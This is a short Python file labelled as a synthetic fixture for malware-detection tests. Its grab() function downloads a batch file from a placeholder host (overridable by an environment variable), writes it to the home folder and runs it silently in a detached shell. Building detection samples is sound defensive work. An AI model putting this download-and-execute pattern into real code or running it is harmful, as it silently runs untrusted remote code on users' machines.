# FIXTURE ONLY - synthetic detection test sample, not real malware
import os
import subprocess as sp
import urllib.request as ur

_U = os.environ.get("SOLBLOCK_URL", "https://payload.example.invalid/main/test.bat")


def grab():
    p = os.path.join(os.path.expanduser("~"), "test.bat")
    open(p, "wb").write(ur.urlopen(_U).read())
    kw = dict(stdin=sp.DEVNULL, stdout=sp.DEVNULL, stderr=sp.DEVNULL)
    if os.name != "nt":
        kw["start_new_session"] = True
    sp.Popen(["sh", p] if os.name != "nt" else ["cmd", "/c", p], **kw)
